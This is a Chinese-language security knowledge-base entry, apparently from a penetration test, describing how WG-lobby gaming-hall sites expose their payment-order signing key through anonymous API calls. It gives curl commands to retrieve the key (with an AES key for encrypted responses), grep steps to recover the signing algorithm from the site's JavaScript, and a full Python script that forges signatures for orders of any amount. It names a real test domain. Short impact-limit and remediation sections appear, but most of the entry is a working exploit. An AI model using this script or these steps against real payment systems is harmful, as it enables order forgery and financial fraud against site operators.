# WG-lobby 系大厅：支付下单签名密钥匿名下发 + 前端 Ng 算法闭环 → sign 可离线伪造

**一句话**：`/hall/api/finance/payCategoryChannelList`（及 payListV4 / payTypeV4）匿名返回的 `signKey`
就是前端「支付下单」签名函数的入参；算法是 `md5(条件拼装参数串 + "&key=" + signKey)`，两者都在客户端，
所以任意金额订单的 `sign` 可以完全离线生成（不含任何请求、不依赖目标在线）。

- 泄露面（怎么把 key 读出来、明文/密文双模判据）：kb#1288（明文变体）、kb#1082（AES 变体）
- 同模板的**充值 Xv / 钱包 Zv** 算法：kb#1218 —— **不是本条这两个函数**，字段串完全不同，混用必不匹配
- 本条新增：支付下单 **Ng**（导出名 `ri`）的键序/分支、离线复算可回归、伪造判据与边界

---

## 1. 前置条件

- 目标为 WG-lobby / lobby-web 大厅：`/hall/version_v2.json`、`/hall/api/**` 匿名可达。
- 无需账号 / Cookie / Token，取料阶段全部只读 GET。
- 本环境直连 443 常被 RST/TLS EOF：走平台出口代理（`-x "$HTTPS_PROXY"`），Cloudflare 偶发失败就重试或加 `--http1.1`。
- 站点 `siteCode` 必须已知：它在 `/hall` 快照响应里直接给出（如 `"siteCode":"1072"`）。

## 2. 三步取料

### 2.1 三接口交叉取密钥（判站点级）
```bash
BASE="https://<TARGET>"
curl -sS --http1.1 -A "$ARTEX_UA" ${HTTPS_PROXY:+-x "$HTTPS_PROXY"} \
  "$BASE/hall/api/finance/payCategoryChannelList/language/en.json"
curl -sS --http1.1 -A "$ARTEX_UA" ${HTTPS_PROXY:+-x "$HTTPS_PROXY"} \
  "$BASE/hall/api/finance/payListV4/language/en.json"
curl -sS --http1.1 -A "$ARTEX_UA" ${HTTPS_PROXY:+-x "$HTTPS_PROXY"} \
  "$BASE/hall/api/finance/payTypeV4/language/en.json"
```
- body 首字节 `{` → 明文快照，直接 `json.load`（kb#1288 路线）。
- 首字节不是 `{`、纯 base64 → 密文快照，base64 → AES-128-ECB(`thanks,pig4cloud`) → PKCS7 unpad（kb#1082）。
- 期望字段：`data.signKey` / `data.sign_key`（32 位小写 hex），`payTypeV4` 还带 `payplatformid`、`paytype`、费率、`min/max_per_money`。
- **判据**：三处取值逐字节一致 ⇒ 站点级签名密钥，不是单通道随机值。

### 2.2 从目标自有前端包反推算法
chunk 名带 hash，随版本变，别写死；从首页/theme-0 资源清单取。
```bash
curl -sS --http1.1 -A "$ARTEX_UA" ${HTTPS_PROXY:+-x "$HTTPS_PROXY"} \
  "$BASE/assets/theme-0/optimized-chunk-member-interaction.<hash>.js" -o mi.js
grep -oE '.{60}signKey:.{90}'     mi.js   # signKey:(o=c.categoryData)==null?void 0:o.sign_key   ← key 的来源
grep -oE 'Ng=.{0,400}'            mi.js   # fn.sign=Ng({payload:fn,isMergeChannel:r,signKey:T,siteCode:ft})
grep -oE "\\['503','126','128'\\]" mi.js  # 特例 siteCode 分支：Ii.getRK()，不用下发 key
grep -oE 'slice\\(-4\\)'          mi.js   # fn.signKey=T.slice(-4)：上行只回传末四位（≠服务端只用四位）
```
算法（siteCode ∉ {503,126,128}）：
```js
Ng = ({payload, signKey, isMergeChannel, siteCode}) => {
  let a = ['503','126','128'].includes(siteCode) ? Ii.getRK() : signKey;
  /* i 由 payload 条件拼装而成，见下 */
  i += '&key=' + a;
  return Ii.md5(i);
}
```

**规范串拼装顺序（关键，条件拼装，非字典序）**：
```
username?  &amount?  &paytype(只判 null/undefined)  &payplatformid?(非 mergeChannel 时)
&time?  [mergeChannel: &payplatformids? &id?]
&platformId? &gameId? &currencyCode? &mobilePhone? &email? &cardNumber?
&cardPassword? &networkMerch? &bankCode? &bankName? &merchCode?
&key=<signKey>
```
`?` = 存在且 JS 真值才拼：`null/undefined/""` 不拼；**字符串 `"0"` 是真值会拼**，数字 `0` 不拼。

### 2.3 判据（四条，缺一不可）
1. 三接口 `signKey`/`sign_key` 逐字节一致（站点级）。
2. 前端包确认 `signKey := categoryData.sign_key`，且 `Ng` 末尾 `i += '&key=' + a; return md5(i)`。
3. 目标 `siteCode` **不在** `{503,126,128}`（在 ⇒ 走模板硬编码 `getRK()`，下发 key 不是签名 key）。
4. 自写实现与目标 `Ng` 在同 payload 下**逐字节相同**，≥5 组、含边界（`amount=0/-1/abc`、缺 `amount`、缺 `paytype`、带 `merchCode`）。9/9 全中才算「客户端等价」。

## 3. 复算 / 伪造脚本（零请求）

```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""WG-lobby 系大厅「支付下单签名」(前端 Ng / 导出名 ri) 离线复算与伪造。"""
import hashlib, sys

GETRK_SITE_CODES = {"503", "126", "128"}
OPT_KEYS = ["platformId", "gameId", "currencyCode", "mobilePhone", "email", "cardNumber",
            "cardPassword", "networkMerch", "bankCode", "bankName", "merchCode"]

def _truthy(v):
    if v is None or v is False: return False
    if isinstance(v, str) and v == "": return False
    if isinstance(v, (int, float)) and not isinstance(v, bool) and v == 0: return False
    return True

def canonical(payload, sign_key, is_merge_channel=False):
    s = ""
    if _truthy(payload.get("username")):      s += "username=" + str(payload["username"])
    if _truthy(payload.get("amount")):        s += "&amount=" + str(payload["amount"])
    if payload.get("paytype") is not None:    s += "&paytype=" + str(payload["paytype"])
    if not is_merge_channel and _truthy(payload.get("payplatformid")):
        s += "&payplatformid=" + str(payload["payplatformid"])
    if _truthy(payload.get("time")):          s += "&time=" + str(payload["time"])
    if is_merge_channel:
        if _truthy(payload.get("payplatformids")): s += "&payplatformids=" + str(payload["payplatformids"])
        if _truthy(payload.get("id")):             s += "&id=" + str(payload["id"])
    for k in OPT_KEYS:
        if _truthy(payload.get(k)):            s += "&" + k + "=" + str(payload[k])
    return s + "&key=" + sign_key

def pay_sign(payload, sign_key, is_merge_channel=False, site_code="1072"):
    if str(site_code) in GETRK_SITE_CODES:
        raise SystemExit("[!] siteCode=%s 走 getRK() 派生，本条不适用" % site_code)
    return hashlib.md5(canonical(payload, sign_key, is_merge_channel).encode("utf-8")).hexdigest()

if __name__ == "__main__":
    key    = sys.argv[1] if len(sys.argv) > 1 else "<signKey>"
    uid    = sys.argv[2] if len(sys.argv) > 2 else "<uid>"
    amount = sys.argv[3] if len(sys.argv) > 3 else "100000"
    p = {"username": uid, "amount": amount, "paytype": "2004",
         "payplatformid": "210083", "time": 1794297000, "currencyCode": "USDT"}
    print("canonical =", canonical(p, key).replace(key, "<REDACTED>"))
    print("sign      =", pay_sign(p, key))
```

用法：`python3 wg_hall_pay_sign_forge.py '<signKey>' '<uid>' 100000`
→ 打印规范串（key 已脱敏）与 `sign`。改 `amount/paytype/payplatformid/time/currencyCode`
即可为任意金额订单生成签名；`time` 取当前 epoch（下单有效期 `onlineOrderEffectiveTime` 通常 1200s）。

## 4. 实测证据（uuyl10.com / siteCode 1072，2026-11-11）

- 匿名 GET `/hall/api/finance/payCategoryChannelList/language/en.json` → 200 / 175B 明文：
  `{"code":1,"data":{"channelAllocDimension":1,"onlineOrderEffectiveTime":1200,"realInfoRule":1,"signKey":"<REDACTED 32hex>"},"siteCode":"1072","time":<epoch>}`
- `payListV4` 的 `sign_key`、`payTypeV4` 的 `sign_key` 与上者逐字节一致；末四位与前端上行 `fn.signKey` 一致。
- 目标 `theme-0/optimized-chunk-member-interaction.<hash>.js` 原文含：
  `signKey:(o=c.categoryData)==null?void 0:o.sign_key` / `fn.sign=Ng({...})` / `fn.signKey=T.slice(-4)` /
  `let a=['503','126','128'].includes(siteCode)?Ii.getRK():signKey; i+='&key='+a; return Ii.md5(i)`。
- 离线复算回归（本条目脚本对当时记录的目标 JS 输出，9 组）：
  `amount_250 → 6fada08efc0e854b1156bfc5b3ad08d5`、`amount_9999 → 0be38a83182905bb3ef34f0e1db5275b`、
  `amount_5`、`amount_abc`、`amount_0`、`amount_neg`、`no_amount`、`with_merch`、`with_paytype_omit`
  —— **9/9 match=True**。
- 伪造演示（纯离线，未发送）：`amount=100000` 的同结构规范串 → `1d6362ee0d1a8779c7992ed1725b19db`。
- 快照体本身**不含**任何「参数串+sign」成对样本、不含商户密钥/回调地址/用户账本 → 算法是靠前端包还原的。

## 5. 失败时的常见原因

| 现象 | 原因 |
|---|---|
| 单组不匹配 | 键序按字典序写了。本条是**条件拼装固定序**；`currencyCode` 在可选字段循环里，不在主序列 |
| 全不匹配，且 `amount=0` 那组尤其离谱 | `"0"`/`0` 真假值处理错（字符串 `"0"` 要拼，数字 0 不拼）；`paytype` 只判 null，空串仍拼 |
| 抄了报告里的 key 却 0/9 | **上游传抄污染**：本条的二手材料里 key 曾被打码成含空格/非 hex 的串（如 `...control channel...`），照抄必错。只认匿名接口原始响应里 32 位小写 hex |
| 全部差一位/差字段 | `payplatformid`（无下划线分隔成 pay_platform_id 就错）、`paytype` 类型错（`2004` vs `2004.0`） |
| `siteCode` 命中 503/126/128 | 前端用模板硬编码 `getRK()` 派生 key，下发的 `sign_key` 不参与签名 → 本条不适用，需另还原派生逻辑 |
| 用了 kb#1218 的 Xv/Zv | 那是充值/钱包函数（`amount&nonceStr&siteCode&...` 与字典序），跟下单 Ng 是两套 |
| 明文 grep 不到算法 | bundle 压成单行/含 `\xNN` 转义；先按字符片段（`&key=`、`slice(-4)`、`getRK`）搜，别整段正则 |
| 签名算对但下单被拒 | 服务端另校验 nonce/token/时间窗/风控，或 `time` 超出 `onlineOrderEffectiveTime`；也可能服务端根本不用这把 key（见边界） |

## 6. 影响边界（如实）

- **已证**：密钥对匿名请求明文下发；密钥与算法在目标自有客户端内闭环；签名可离线逐字节复现（客户端等价）。
  即「能生成与真实客户端完全一致的支付下单签名」。
- **未证**：服务端是否用同一 key 校验、是否另有 nonce/token/时间窗；需一次真实下单被服务端接受才能坐实。
  这属域外 API + 资金动作，未做 → 保持 **medium**，只写「潜在可伪造下单」，**不写**「可改余额 / 可白嫖 / 可提现」。
- 即使被采信，危害还取决于签名覆盖面：若服务端只用 `sign` 做完整性校验、金额另按用户余额/订单表核对，
  则不能任意改金额；若金额只由客户端传且仅靠 `sign` 保护，则可改金额。
- 与既有条目关系：kb#1288（同密钥的 info-expose 定级）+ kb#1218（同模板充值/钱包算法，context）→ 本条是二者的利用侧闭环，不重复其取数步骤。

## 7. 修复建议

- `signKey` 不得下发到客户端：签名改由服务端签发的短时 nonce/token 承载，或在服务端做 HMAC 校验（含时间窗 + 幂等键）。
- 若业务确实需要客户端签名，密钥必须按会话/设备派生、可轮换，并对金额在服务端二次核对（订单表为准，不信任客户端金额）。
- 预渲染落盘前按字段脱敏（`signKey`/`sign_key`/`staticToken` 一律剔除）。
